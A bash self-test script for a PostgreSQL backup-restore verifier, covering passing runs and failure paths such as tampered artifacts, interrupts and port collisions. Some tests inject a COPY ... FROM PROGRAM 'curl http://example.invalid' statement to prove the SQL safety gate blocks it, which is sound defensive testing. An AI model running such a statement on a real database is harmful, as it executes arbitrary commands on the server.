#!/usr/bin/env bash
# Synthetic tests for the recovery tooling: one passing end-to-end run plus the
# failure paths that must never be able to reach PASS. No production access, no
# production data, no network: a local cluster stands in for the source.
#
#   PG_BIN=... GNUPG_RUN=<short path> bash scripts/recovery/selftest.sh <scratch-root>
#
# The scratch root is destroyed and recreated. Every artifact it writes contains
# synthetic rows only, which is why this is the one place a passphrase may come
# from a file.
set -uo pipefail   # deliberately not -e: this script runs failing commands

ROOT="${1:?usage: selftest.sh <scratch-root>}"
F1A="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO="${REPO_DIR:-$(cd "$F1A/../.." && pwd)}"
B="${PG_BIN:?set PG_BIN to the PostgreSQL 17 bin directory}"
GPGRUN="${GNUPG_RUN:?set GNUPG_RUN to a SHORT path for the throwaway GnuPG home}"
export PATH="$B:$PATH"

SRC="$ROOT/source"; WORK="$ROOT/work"; DEST="$ROOT/artifacts"; SBX="$ROOT/sandbox"
LOGS="$ROOT/logs"
SRC_PORT="${SELFTEST_SRC_PORT:-55435}"
SBX_PORT="${SELFTEST_SANDBOX_PORT:-55436}"
DEAD_PORT="${SELFTEST_DEAD_PORT:-55999}"
SRC_DB="selftest_source"
PASS_FILE="$ROOT/passphrase.txt"

PASSED=0; FAILED=0
ok()   { PASSED=$((PASSED+1)); printf '  [ok]   %s\n' "$1"; }
bad()  { FAILED=$((FAILED+1)); printf '  [FAIL] %s\n' "$1"; }
check(){ if [ "$2" = "0" ]; then ok "$1"; else bad "$1"; fi; }
head2(){ printf '\n--- %s ---\n' "$1"; }

selftest_cleanup() {
  "$B/pg_ctl" -D "$SRC/data" -m immediate stop >/dev/null 2>&1 || true
  "$B/pg_ctl" -D "$SBX/data" -m immediate stop >/dev/null 2>&1 || true
  gpgconf --kill gpg-agent >/dev/null 2>&1 || true
  rm -rf "$GPGRUN" "$PASS_FILE" "$SRC" "$SBX" "$DEST" 2>/dev/null || true
  printf '\nsynthetic clusters, artifacts and the passphrase file are removed; logs: %s\n' "$LOGS"
}
trap selftest_cleanup EXIT
trap 'echo "[selftest interrupted]" >&2; exit 130' INT TERM

rm -rf "$ROOT"; mkdir -p "$SRC" "$WORK" "$DEST" "$LOGS"
printf 'selftest-not-a-production-passphrase-%s\n' "$$" > "$PASS_FILE"

# --------------------------------------------------------------------- A ---
head2 "A  synthetic source cluster"
"$B/initdb" -D "$SRC/data" -U postgres -A trust --encoding=UTF8 --locale=C \
  --locale-provider=icu --icu-locale=en-US > "$LOGS/src_initdb.log" 2>&1 || { bad "source initdb"; exit 1; }
cat >> "$SRC/data/postgresql.conf" <<CONF

listen_addresses = '127.0.0.1'
port = $SRC_PORT
fsync = off
synchronous_commit = off
log_min_messages = warning
lc_messages = 'C'
timezone = 'UTC'
CONF
"$B/pg_ctl" -D "$SRC/data" -l "$SRC/server.log" start > "$LOGS/src_pgctl.log" 2>&1 &
SRCQ=("$B/psql" -h 127.0.0.1 -p "$SRC_PORT" -U postgres -X -q)
for _ in $(seq 1 60); do "${SRCQ[@]}" -At -d postgres -c "select 1" >/dev/null 2>&1 && break; sleep 1; done
"${SRCQ[@]}" -At -d postgres -c "select 1" >/dev/null 2>&1 || { bad "source cluster did not start"; exit 1; }
"${SRCQ[@]}" -d postgres -c "create database $SRC_DB encoding 'UTF8' locale_provider icu icu_locale 'en-US' template template0" >/dev/null 2>&1
SRCDB=("${SRCQ[@]}" -d "$SRC_DB" -v ON_ERROR_STOP=1)
"${SRCDB[@]}" -f "$F1A/bootstrap.sql"        > "$LOGS/src_bootstrap.log" 2>&1 || { bad "source bootstrap"; exit 1; }
"${SRCDB[@]}" -f "$F1A/selftest-platform.sql" > "$LOGS/src_platform.log" 2>&1 || { bad "platform stand-ins"; exit 1; }
for m in 20260729000000_phase_0_foundation 20260802000000_item_categorization \
         20260802010000_item_display_names 20260803000000_merchant_brand_labels \
         20261107000000_feedback 20261115000000_per_account_categories; do
  "${SRCDB[@]}" -f "$REPO/supabase/migrations/$m.sql" > "$LOGS/src_$m.log" 2>&1 \
    || { bad "applying $m to the synthetic source"; sed -n '1,8p' "$LOGS/src_$m.log"; exit 1; }
done
"${SRCDB[@]}" -f "$F1A/selftest-data.sql" > "$LOGS/src_data.log" 2>&1 || { bad "synthetic rows"; sed -n '1,8p' "$LOGS/src_data.log"; exit 1; }
SRC_USERS="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from auth.users")"
SRC_EXP="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from public.expenses")"
SRC_CAT="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from public.categories")"
ok "source ready: $SRC_USERS auth users, $SRC_EXP expenses, $SRC_CAT categories (trigger-seeded)"

# --------------------------------------------------------------------- B ---
head2 "B  local stand-ins for the CLI dump scripts"
# Same shape the CLI emits, including the abbreviated --quote-all-identifier that
# capture.sh has to rewrite for the Windows getopt, and the same idempotent-DDL
# and commented-platform-roles post-processing the CLI applies.
IDEMPOTENT="sed -E 's/^CREATE SCHEMA /CREATE SCHEMA IF NOT EXISTS /; s/^CREATE TABLE /CREATE TABLE IF NOT EXISTS /'"
PLATFORM_ROLES='anon|authenticated|authenticator|dashboard_user|pgbouncer|postgres|service_role|supabase_admin|supabase_auth_admin|supabase_storage_admin|supabase_functions_admin|supabase_read_only_user|supabase_replication_admin|pgsodium_keyholder|pgsodium_keyiduser|pgsodium_keymaker|pgtle_admin'
cat > "$WORK/official_role.txt" <<EOF
pg_dumpall \\
    --roles-only --no-role-passwords --quote-all-identifier  \\
  | sed -E 's/^(CREATE|ALTER) ROLE ("?)($PLATFORM_ROLES)\\2/-- &/'
EOF
for spec in "auth:--schema-only --schema=auth" "storage:--schema-only --schema=storage" \
            "schema:--schema-only --schema=public" "data:--data-only --schema=public --schema=auth --schema=storage"; do
  name="${spec%%:*}"; flags="${spec#*:}"
  cat > "$WORK/official_${name}.txt" <<EOF
pg_dump \\
    $flags --no-owner --no-privileges --quote-all-identifier  \\
  | $IDEMPOTENT
EOF
done
ok "generated $(cd "$WORK" && echo official_*.txt | wc -w) dump-script stand-ins"

export PGHOST=127.0.0.1 PGPORT="$SRC_PORT" PGUSER=postgres PGDATABASE="$SRC_DB"
export PG_BIN="$B" SANDBOX_DIR="$SBX" SANDBOX_PORT="$SBX_PORT" GNUPG_RUN="$GPGRUN"
export REC_SELFTEST=1 REC_SELFTEST_PASSPHRASE_FILE="$PASS_FILE"
export SUPABASE_REF="selftest" SUPABASE_REGION="selftest"

run_verify() {   # run_verify <logname> [extra env assignments are already exported]
  local log="$LOGS/$1.log" rc=0
  bash "$F1A/verify-restore.sh" "$F1A" "$WORK" "$DEST" > "$log" 2>&1 || rc=$?
  echo "$rc" > "$LOGS/$1.rc"
  return "$rc"
}
assert_cleaned() {  # assert_cleaned <label>
  local leftovers=""
  [ -e "$SBX" ] && leftovers="$leftovers sandbox"
  [ -e "$GPGRUN" ] && leftovers="$leftovers gnupg-home"
  [ -e "$WORK/inv_prod" ] && leftovers="$leftovers inv_prod"
  [ -e "$WORK/inv_sandbox" ] && leftovers="$leftovers inv_sandbox"
  [ -e "$WORK/restore.log" ] && leftovers="$leftovers restore.log"
  [ -e "$WORK/tamper.gpg" ] && leftovers="$leftovers tamper.gpg"
  [ -e "$WORK/diffs" ] && leftovers="$leftovers diffs"
  if [ -z "$leftovers" ]; then ok "$1: sandbox, GnuPG home and sensitive temporaries removed"
  else bad "$1: left behind:$leftovers"; fi
}
assert_source_clean() {  # nothing may be left holding a snapshot on the source
  local n
  n="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from pg_stat_activity where datname = '$SRC_DB' and pid <> pg_backend_pid() and (xact_start is not null or query like 'select pg_sleep%')" 2>/dev/null || echo "?")"
  if [ "$n" = "0" ]; then ok "$1: no session left open on the source"
  else bad "$1: $n session(s) still open on the source (snapshot holder leak)"; fi
}
make_inv_prod() {  # rebuild the source-side inventory for artifact-only runs
  rm -rf "$WORK/inv_prod"; mkdir -p "$WORK/inv_prod"
  sed "s|@OUT@|$WORK/inv_prod|g" "$F1A/inventory.sql.tmpl" > "$WORK/inv_src.sql"
  "${SRCQ[@]}" -d "$SRC_DB" -v ON_ERROR_STOP=1 -f "$WORK/inv_src.sql" > "$LOGS/inv_src.log" 2>&1 \
    || { bad "rebuilding the source inventory"; return 1; }
  : > "$WORK/inv_prod/00_snapshot.txt"; : > "$WORK/inv_prod/98_inventory_done.txt"
}
reencrypt() {  # reencrypt <source-artifact> <out-artifact> <mutator-command...>
  local src="$1" out="$2"; shift 2
  local plain="$ROOT/mutate.sql"
  gpg --batch --pinentry-mode loopback --passphrase-file "$PASS_FILE" --quiet \
      --decrypt --output "$plain" "$src" 2>/dev/null || return 1
  "$@" "$plain" || return 1
  rm -f "$out"
  gpg --batch --pinentry-mode loopback --passphrase-file "$PASS_FILE" --yes --quiet \
      --symmetric --cipher-algo AES256 --s2k-mode 3 --s2k-digest-algo SHA512 \
      --s2k-count 65011712 --force-mdc --compress-algo zlib --output "$out" "$plain" 2>/dev/null || return 1
  rm -f "$plain"
}
expect_blocked() {  # expect_blocked <label> <log> <pattern>
  local label="$1" log="$2" pattern="$3" rc
  rc="$(cat "${log%.log}.rc" 2>/dev/null || echo 0)"
  if [ "$rc" = "0" ]; then bad "$label: the run exited 0"; return; fi
  if grep -q "\[RESULT\] PASS" "$log"; then bad "$label: the run still printed PASS"; return; fi
  if grep -qE "$pattern" "$log"; then ok "$label: blocked ($(grep -oE "$pattern" "$log" | head -1))"
  else bad "$label: blocked, but not for the expected reason"; sed -n '$p' "$log"; fi
}

# --------------------------------------------------------------------- C ---
head2 "C  passing end-to-end run, with no migration history at the source"
if run_verify good_absent; then
  ok "verify-restore PASS"
  grep -q "^VERDICT|PASS" "$WORK/comparison.txt" && ok "comparison VERDICT|PASS" || bad "comparison verdict"
  grep -q "parts=6 end_marker=1" "$LOGS/good_absent.log" && ok "six parts, stream terminated" || bad "part census"
  grep -q "history_absent_marker=1" "$LOGS/good_absent.log" && ok "absent history recorded in the artifact" || bad "absent-history marker"
  grep -q "MATCH|30_auth_row_counts" "$WORK/comparison.txt" && ok "auth row counts compared and identical" || bad "auth row counts"
  grep -q "MATCH|31_storage_row_counts" "$WORK/comparison.txt" && ok "storage row counts compared and identical" || bad "storage row counts"
  grep -q "DECLARED|30_auth_row_counts|auth.schema_migrations|source=" "$WORK/comparison.txt" \
    && ok "the declared platform table is recorded with both counts, not silently skipped" || bad "declared platform table"
  grep -q "DECLARED|31_storage_row_counts|storage.migrations|source=" "$WORK/comparison.txt" \
    && ok "the declared storage service table is recorded too" || bad "declared storage table"
  grep -q "MATCH|32_migration_history" "$WORK/comparison.txt" && ok "migration-history state compared and identical" || bad "history comparison"
  grep -q "MATCH|fk_orphans|0 orphan rows across [1-9]" "$WORK/comparison.txt" && ok "FK scan covered a non-zero number of keys" || bad "FK scan coverage"
  grep -q "no statement reaches outside the sandbox" "$LOGS/good_absent.log" \
    && ok "SQL gate passed although a row's text contains COPY FROM PROGRAM, dblink and pg_read_file" \
    || bad "SQL gate false positive on row text"
  grep -q "sandbox ownership proven: data_directory is" "$LOGS/good_absent.log" \
    && ok "sandbox ownership proven from the server's own data_directory" || bad "sandbox ownership assertion"
  grep -q "SQL gate: [1-9][0-9]* lines scanned" "$LOGS/good_absent.log" \
    && ok "the SQL gate reported the stream it scanned" || bad "SQL gate coverage"
  grep -q "MATCH: recreated definition is identical to the backup's statement" "$LOGS/good_absent.log" \
    && ok "auth trigger recreated from the artifact and identical to the source definition" || bad "auth trigger definition"
  grep -qE "personal uncategorized rows: 1 \(expected 1\)" "$LOGS/good_absent.log" \
    && ok "auth trigger functionally verified: a new account was seeded, then removed" || bad "auth trigger functional check"
  grep -q "every check passed; the verdict is printed after cleanup" "$LOGS/good_absent.log" \
    && ok "the verdict was deferred until after cleanup" || bad "verdict ordering"
  CLEAN_AT="$(grep -n "secure cleanup: sandbox, GnuPG home" "$LOGS/good_absent.log" | head -1 | cut -d: -f1)"
  PASS_AT="$(grep -n "\[RESULT\] PASS" "$LOGS/good_absent.log" | head -1 | cut -d: -f1)"
  if [ -n "$CLEAN_AT" ] && [ -n "$PASS_AT" ] && [ "$CLEAN_AT" -lt "$PASS_AT" ]; then
    ok "cleanup succeeded (line $CLEAN_AT) before PASS was printed (line $PASS_AT)"
  else bad "PASS was not printed after a successful cleanup (clean=$CLEAN_AT pass=$PASS_AT)"; fi
  ls "$DEST"/MANIFEST_*.txt >/dev/null 2>&1 && ok "manifest written" || bad "manifest"
  GOOD_ART="$(ls -t "$DEST"/fintrack_*.sql.gpg | head -1)"
  assert_cleaned "C"
  assert_source_clean "C"
else
  bad "verify-restore did not pass on the happy path"; sed -n '1,40p' "$LOGS/good_absent.log"
  GOOD_ART=""
fi

# --------------------------------------------------------------------- D ---
head2 "D  passing run with a migration history present at the source"
"${SRCQ[@]}" -d "$SRC_DB" -v ON_ERROR_STOP=1 >/dev/null 2>&1 <<'SQL'
create schema if not exists supabase_migrations;
create table if not exists supabase_migrations.schema_migrations (version text not null primary key);
alter table supabase_migrations.schema_migrations add column if not exists statements text[];
alter table supabase_migrations.schema_migrations add column if not exists name text;
insert into supabase_migrations.schema_migrations(version, name) values
  ('20260729000000','phase_0_foundation'), ('20260802000000','item_categorization'),
  ('20261115000000','per_account_categories') on conflict (version) do nothing;
SQL
if run_verify good_present; then
  ok "verify-restore PASS with a history present"
  grep -q "history_objects=[1-9]" "$LOGS/good_present.log" && ok "history objects carried in the artifact" || bad "history objects"
  grep -qE "restored: schema=present\|versions=20260729000000,20260802000000,20261115000000" "$LOGS/good_present.log" \
    && ok "restored history lists exactly the captured versions" || bad "restored history versions"
  grep -q "MATCH|32_migration_history" "$WORK/comparison.txt" && ok "history state identical after restore" || bad "history comparison"
  PRESENT_ART="$(ls -t "$DEST"/fintrack_*.sql.gpg | head -1)"
  assert_cleaned "D"
  assert_source_clean "D"
else
  bad "verify-restore did not pass with a history present"; sed -n '1,40p' "$LOGS/good_present.log"
  PRESENT_ART=""
fi
"${SRCQ[@]}" -d "$SRC_DB" -c "drop schema supabase_migrations cascade" >/dev/null 2>&1

# --------------------------------------------------------------------- E ---
head2 "E  failure paths: none of these may produce PASS"
inject_unsafe() { printf '\nCOPY "public"."loot" FROM PROGRAM %s;\n' "'curl http://example.invalid'" >> "$1"; }
inject_conflict() { printf '\nCREATE TABLE "public"."expenses" ("x" integer);\n' >> "$1"; }
drop_history_part() { awk '/^-- @@FINTRACK-PART history /{skip=1} /^-- @@FINTRACK-END /{skip=0} !skip' "$1" > "$1.tmp" && mv "$1.tmp" "$1"; }
drop_trigger_stmt() { grep -v 'CREATE TRIGGER "on_auth_user_created_seed_categories"' "$1" > "$1.tmp" && mv "$1.tmp" "$1"; }
# A table that is NOT in platform-unrestored-tables.txt, so the loss has to be
# caught by the comparison rather than filtered out as a declared exception.
drop_auth_row() { awk 'BEGIN{done=0} /^COPY "auth"\."audit_log_entries"/{c=1} {if (c==1 && done==0 && /^00000000-0000-4000-8000-00000000a003/) {done=1; next} print}' "$1" > "$1.tmp" && mv "$1.tmp" "$1"; }

if [ -n "$GOOD_ART" ]; then
  for case in "unsafe:inject_unsafe:unsafe SQL found in the artifact" \
              "conflict:inject_conflict:not declared as expected" \
              "nohistory:drop_history_part:artifact parts" \
              "authrow:drop_auth_row:comparison did not pass" \
              "notrigger:drop_trigger_stmt:trigger statement in the artifact"; do
    name="${case%%:*}"; rest="${case#*:}"; mut="${rest%%:*}"; pattern="${rest#*:}"
    if reencrypt "$GOOD_ART" "$ROOT/mutated_$name.sql.gpg" "$mut"; then
      make_inv_prod || continue
      REC_ARTIFACT="$ROOT/mutated_$name.sql.gpg" run_verify "fail_$name"
      expect_blocked "E/$name" "$LOGS/fail_$name.log" "$pattern"
      if [ "$name" = "unsafe" ]; then
        if [ -f "$WORK/restore.log" ]; then bad "E/unsafe: a restore log exists, so statements ran before the gate"
        else ok "E/unsafe: refused before any statement ran (no restore log)"; fi
      fi
      assert_cleaned "E/$name"
      rm -f "$ROOT/mutated_$name.sql.gpg"
    else
      bad "E/$name: could not build the mutated artifact"
    fi
  done
else
  bad "E: skipped, no good artifact to mutate"
fi

head2 "E5 a verification command that cannot run must fail, not pass"
if make_inv_prod; then
  rc=0
  SANDBOX_PORT="$DEAD_PORT" bash "$F1A/compare.sh" "$F1A" "$WORK" > "$LOGS/fail_deadport.log" 2>&1 || rc=$?
  [ "$rc" != "0" ] && ok "compare.sh exited $rc against an unreachable sandbox" || bad "compare.sh exited 0 against an unreachable sandbox"
  grep -q "^VERDICT|FAIL" "$WORK/comparison.txt" && ok "verdict FAIL" || bad "verdict was not FAIL"
  grep -q "BLOCKED|fk_orphans" "$WORK/comparison.txt" && ok "the FK scan reports BLOCKED instead of 0 orphans" || bad "FK scan did not report BLOCKED"
  grep -q "MATCH|fk_orphans" "$WORK/comparison.txt" && bad "the FK scan still claimed a match" || ok "no false MATCH anywhere in the report"
fi

head2 "E6 interruption"
# A background child of a non-interactive shell inherits SIGINT ignored, and a
# signal ignored on entry cannot be trapped, so job control has to be on for the
# interrupt to reach the script at all. Both signals the tooling claims to handle
# are exercised.
if [ -n "$GOOD_ART" ]; then
  for sig in INT TERM; do
    make_inv_prod || continue
    rm -f "$LOGS/fail_sig$sig.log"
    set -m
    REC_ARTIFACT="$GOOD_ART" bash "$F1A/verify-restore.sh" "$F1A" "$WORK" "$DEST" \
      > "$LOGS/fail_sig$sig.log" 2>&1 &
    BGPID=$!
    set +m
    for _ in $(seq 1 60); do [ -e "$SBX/data/postmaster.pid" ] && break; sleep 1; done
    kill -"$sig" "$BGPID" 2>/dev/null
    IRC=0; wait "$BGPID" || IRC=$?
    if [ "$IRC" != "0" ]; then ok "SIG$sig: run exited $IRC"; else bad "SIG$sig: run exited 0"; fi
    if grep -q "\[RESULT\] PASS" "$LOGS/fail_sig$sig.log"; then bad "SIG$sig: run printed PASS"
    else ok "SIG$sig: no PASS printed"; fi
    assert_cleaned "E6/$sig"
    assert_source_clean "E6/$sig"
  done
fi


# --------------------------------------------------------------------- F ---
# Regression tests for the review findings closed in SEARCH-02F.2B.
head2 "F1 a directory this tooling did not create is never reused or deleted"
if [ -n "$GOOD_ART" ] && make_inv_prod; then
  rc=0
  SANDBOX_DIR="$SRC" REC_ARTIFACT="$GOOD_ART" \
    bash "$F1A/verify-restore.sh" "$F1A" "$WORK" "$DEST" > "$LOGS/fail_dirreuse.log" 2>&1 || rc=$?
  if [ "$rc" != "0" ]; then ok "F1: refused the source cluster's own directory (exit $rc)"
  else bad "F1: the run adopted an unrelated directory"; fi
  grep -q "\[RESULT\] PASS" "$LOGS/fail_dirreuse.log" && bad "F1: printed PASS" || ok "F1: no PASS printed"
  grep -q "refusing to reuse or delete a directory this tooling did not create" "$LOGS/fail_dirreuse.log" \
    && ok "F1: blocked for the stated reason" || { bad "F1: blocked for another reason"; sed -n '$p' "$LOGS/fail_dirreuse.log"; }
  if [ -s "$SRC/data/PG_VERSION" ] && [ -f "$SRC/data/postmaster.pid" ]; then
    ok "F1: the unrelated cluster is still in place and running"
  else bad "F1: the unrelated cluster was damaged"; fi
  n="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from auth.users" 2>/dev/null || echo "?")"
  [ "$n" = "$SRC_USERS" ] && ok "F1: the unrelated cluster's rows are unchanged ($n)" \
    || bad "F1: source rows changed ($n, expected $SRC_USERS)"
fi

head2 "F2 a port another cluster already answers on is refused"
if [ -n "$GOOD_ART" ] && make_inv_prod; then
  rc=0
  SANDBOX_DIR="$ROOT/sbx_collide" SANDBOX_PORT="$SRC_PORT" REC_ARTIFACT="$GOOD_ART" \
    bash "$F1A/verify-restore.sh" "$F1A" "$WORK" "$DEST" > "$LOGS/fail_portcollide.log" 2>&1 || rc=$?
  if [ "$rc" != "0" ]; then ok "F2: refused a port the source cluster answers on (exit $rc)"
  else bad "F2: the run started a sandbox on an occupied port"; fi
  grep -q "\[RESULT\] PASS" "$LOGS/fail_portcollide.log" && bad "F2: printed PASS" || ok "F2: no PASS printed"
  grep -q "already has a PostgreSQL server accepting connections" "$LOGS/fail_portcollide.log" \
    && ok "F2: blocked for the stated reason" || { bad "F2: blocked for another reason"; sed -n '$p' "$LOGS/fail_portcollide.log"; }
  # The decisive part: the cleanup path must not have touched the other cluster.
  grep -q "sandbox ownership was never proven; no database was dropped" "$LOGS/fail_portcollide.log" \
    && ok "F2: cleanup dropped no database, ownership having never been proven" || bad "F2: cleanup was not ownership-gated"
  dbs="$("${SRCQ[@]}" -At -d postgres -c "select count(*) from pg_database where datname in ('$SRC_DB','fintrack_restore')" 2>/dev/null || echo "?")"
  [ "$dbs" = "1" ] && ok "F2: the other cluster still has exactly its own database" \
    || bad "F2: database set on the other cluster changed (count=$dbs)"
  n="$("${SRCQ[@]}" -At -d "$SRC_DB" -c "select count(*) from auth.users" 2>/dev/null || echo "?")"
  [ "$n" = "$SRC_USERS" ] && ok "F2: the other cluster's rows are unchanged ($n)" \
    || bad "F2: source rows changed ($n, expected $SRC_USERS)"
  [ -e "$ROOT/sbx_collide" ] && bad "F2: the directory it did claim was left behind" \
    || ok "F2: the directory it claimed itself was removed"
fi

head2 "F3 PASS is reported only after a successful cleanup"
BUSY="$ROOT/busy"
rm -rf "$BUSY"; mkdir -p "$BUSY"; echo locked > "$BUSY/held.txt"
LOCKER=""
if command -v powershell >/dev/null 2>&1; then
  powershell -NoProfile -Command \
    "\$f=[System.IO.File]::Open('$(cygpath -w "$BUSY/held.txt")',[System.IO.FileMode]::Open,[System.IO.FileAccess]::ReadWrite,[System.IO.FileShare]::Read); Start-Sleep -Seconds 60; \$f.Close()" \
    >/dev/null 2>&1 &
  LOCKER=$!
  for _ in 1 2 3 4 5 6 7 8 9 10; do
    rm -rf "$BUSY" 2>/dev/null
    [ -e "$BUSY" ] && break
    mkdir -p "$BUSY"; echo locked > "$BUSY/held.txt"; sleep 1
  done
  [ -e "$BUSY" ] || { kill "$LOCKER" 2>/dev/null; LOCKER=""; }
fi
cat > "$ROOT/cleanup_harness.sh" <<'EOS'
# Harness: cleanup cannot complete, so no PASS may be printed.
set -uo pipefail
. "$1/lib.sh"
unset SANDBOX_DIR
export GNUPGHOME="$2"; mkdir -p "$GNUPGHOME"
if [ "${3:-}" = "stub" ]; then rec_remove_path() { return 1; }; fi
rec_cleanup_register_path "$4"
rec_cleanup_init
rec_pass_when_clean "harness: all checks passed"
EOS
if [ -n "$LOCKER" ]; then MODE="real"; else MODE="stub"; fi
printf '  cleanup-failure mode: %s\n' "$MODE"
rc=0
PG_BIN="$B" bash "$ROOT/cleanup_harness.sh" "$F1A" "$ROOT/h_gpg" "$MODE" "$BUSY" \
  > "$LOGS/fail_cleanup.log" 2>&1 || rc=$?
[ "$rc" != "0" ] && ok "F3: a run whose cleanup failed exits $rc" || bad "F3: exited 0 despite a failed cleanup"
grep -q "\[RESULT\] PASS" "$LOGS/fail_cleanup.log" && bad "F3: printed PASS anyway" || ok "F3: no PASS printed"
grep -q "CLEANUP INCOMPLETE" "$LOGS/fail_cleanup.log" && ok "F3: reported CLEANUP INCOMPLETE" || bad "F3: did not report the leftovers"
grep -q "every check passed, but cleanup did not complete" "$LOGS/fail_cleanup.log" \
  && ok "F3: the verdict says the checks passed but the run did not" || bad "F3: no deferred-verdict line"
if [ -n "$LOCKER" ]; then kill "$LOCKER" 2>/dev/null || true; wait "$LOCKER" 2>/dev/null || true; fi
sleep 1; rm -rf "$BUSY" "$ROOT/h_gpg" 2>/dev/null || true

head2 "F4 a SQL scan that cannot run is not a clean result"
cat > "$ROOT/gate_harness.sh" <<'EOS'
set -uo pipefail
. "$1/lib.sh"
rc=0
rec_sql_gate "$2" "$3" || rc=$?
printf 'gate_rc=%s\n' "$rc"
EOS
printf 'CREATE TABLE "public"."t" ("x" integer);\nCOPY "public"."t" FROM stdin;\nCOPY z FROM PROGRAM curl\n\\.\n' > "$ROOT/gate_clean.sql"
printf 'CREATE TABLE "public"."t" ("x" integer);\nCOPY "public"."loot" FROM PROGRAM %s;\n' "'curl http://example.invalid'" > "$ROOT/gate_unsafe.sql"
G_OUT="$(bash "$ROOT/gate_harness.sh" "$F1A" "$ROOT/g_find.txt" "$ROOT/g_lines.txt" < "$ROOT/gate_clean.sql" 2>&1)"
[ "$G_OUT" = "gate_rc=0" ] && ok "F4: clean stream passes, although a COPY data row mentions FROM PROGRAM" \
  || bad "F4: clean stream did not pass ($G_OUT)"
[ "$(cat "$ROOT/g_lines.txt" 2>/dev/null)" = "4" ] && ok "F4: the scan reported the 4 lines it read" \
  || bad "F4: wrong line count ($(cat "$ROOT/g_lines.txt" 2>/dev/null))"
G_OUT="$(bash "$ROOT/gate_harness.sh" "$F1A" "$ROOT/g_find.txt" "$ROOT/g_lines.txt" < "$ROOT/gate_unsafe.sql" 2>&1)"
[ "$G_OUT" = "gate_rc=1" ] && ok "F4: unsafe statement reported as a finding (rc 1)" || bad "F4: unsafe statement not reported ($G_OUT)"
grep -q "^copy_program|" "$ROOT/g_find.txt" && ok "F4: the finding names the construct" || bad "F4: finding not recorded"
mkdir -p "$ROOT/fakebin"
printf '#!/bin/sh\nexit 3\n' > "$ROOT/fakebin/awk"; chmod +x "$ROOT/fakebin/awk"
# PATH is searched by the shell, so this entry has to be POSIX-form even when
# the scratch root is given in native Windows form.
FAKEBIN="$(cygpath -u "$ROOT/fakebin" 2>/dev/null || printf '%s' "$ROOT/fakebin")"
G_OUT="$(PATH="$FAKEBIN:$PATH" bash "$ROOT/gate_harness.sh" "$F1A" "$ROOT/g_find.txt" "$ROOT/g_lines.txt" < "$ROOT/gate_clean.sql" 2>&1)"
[ "$G_OUT" = "gate_rc=2" ] && ok "F4: a scanner that exits non-zero propagates as rc 2, not as a pass" \
  || bad "F4: scanner failure was swallowed ($G_OUT)"
grep -q "^gate_scanner_failed|" "$ROOT/g_find.txt" && ok "F4: the failure is recorded in the findings file" || bad "F4: failure not recorded"
rm -rf "$ROOT/fakebin" "$ROOT/g_find.txt" "$ROOT/g_lines.txt" "$ROOT/gate_clean.sql" "$ROOT/gate_unsafe.sql"

# --------------------------------------------------------------------- F5 ---
head2 "F5 extracting a statement must not break the decryption pipe"
# The synthetic artifacts above are a few kilobytes, so a scan that closed the
# pipe as soon as it had the statement still let GnuPG finish inside the pipe
# buffer. At production size it cannot: this builds a stream far larger than any
# pipe buffer, which is where the broken pipe looked like a decryption failure.
BIGP="$ROOT/big_plain.sql"
TRG='CREATE TRIGGER "on_auth_user_created_seed_categories" AFTER INSERT ON "auth"."users" FOR EACH ROW EXECUTE FUNCTION "public"."seed_user_categories"();'
{
  printf -- '-- @@FINTRACK-PART auth 20000101T000000Z\n'
  printf '%s\n' "$TRG"
  seq 1 60000 | sed -E 's/^/-- filler line /; s/$/ pushing the stream past the pipe buffer/'
} > "$BIGP"
gpg --batch --pinentry-mode loopback --passphrase-file "$PASS_FILE" --yes --quiet \
    --symmetric --cipher-algo AES256 --s2k-mode 3 --s2k-digest-algo SHA512 \
    --s2k-count 65011712 --force-mdc --compress-algo zlib \
    --output "$ROOT/big.gpg" "$BIGP" 2>/dev/null
printf '  stream: %s bytes plaintext, %s bytes encrypted\n' \
  "$(stat -c %s "$BIGP" 2>/dev/null)" "$(stat -c %s "$ROOT/big.gpg" 2>/dev/null)"
cat > "$ROOT/extract_harness.sh" <<'EOS'
set -uo pipefail
. "$1/lib.sh"
. "$1/auth-trigger.sh"
export GNUPGHOME="$2"
rec_gnupg_home_init
rec_extract_trigger_statement "$3" "$4" "$5"
echo extract_ok
EOS
rc=0
bash "$ROOT/extract_harness.sh" "$F1A" "$GPGRUN" "$ROOT/big.gpg" "$ROOT/big_stmt.sql" "$ROOT/big_gpg.log" \
  > "$LOGS/f5_extract.log" 2>&1 || rc=$?
if [ "$rc" = "0" ]; then ok "F5: the extraction survived a multi-megabyte stream (exit 0)"
else bad "F5: extraction failed on a large stream (exit $rc)"; sed -n '1,4p' "$LOGS/f5_extract.log"; fi
grep -q "extract_ok" "$LOGS/f5_extract.log" && ok "F5: no broken pipe reported as a decryption failure" \
  || bad "F5: the harness did not finish"
LINES="$(wc -l < "$ROOT/big_stmt.sql" 2>/dev/null | tr -d ' ' || true)"
[ "${LINES:-0}" = "1" ] && ok "F5: exactly the one trigger statement was extracted" \
  || bad "F5: wrong statement count (${LINES:-none})"
grep -q "on_auth_user_created_seed_categories" "$ROOT/big_stmt.sql" 2>/dev/null \
  && ok "F5: the extracted statement is the trigger" || bad "F5: extracted the wrong line"
rm -f "$BIGP" "$ROOT/big.gpg" "$ROOT/big_stmt.sql" "$ROOT/big_gpg.log" "$ROOT/extract_harness.sh"

head2 "summary"
printf '  passed: %s\n  failed: %s\n' "$PASSED" "$FAILED"
if [ "$FAILED" = "0" ]; then printf '\n[SELFTEST] PASS\n'; exit 0; fi
printf '\n[SELFTEST] FAIL\n'; exit 1
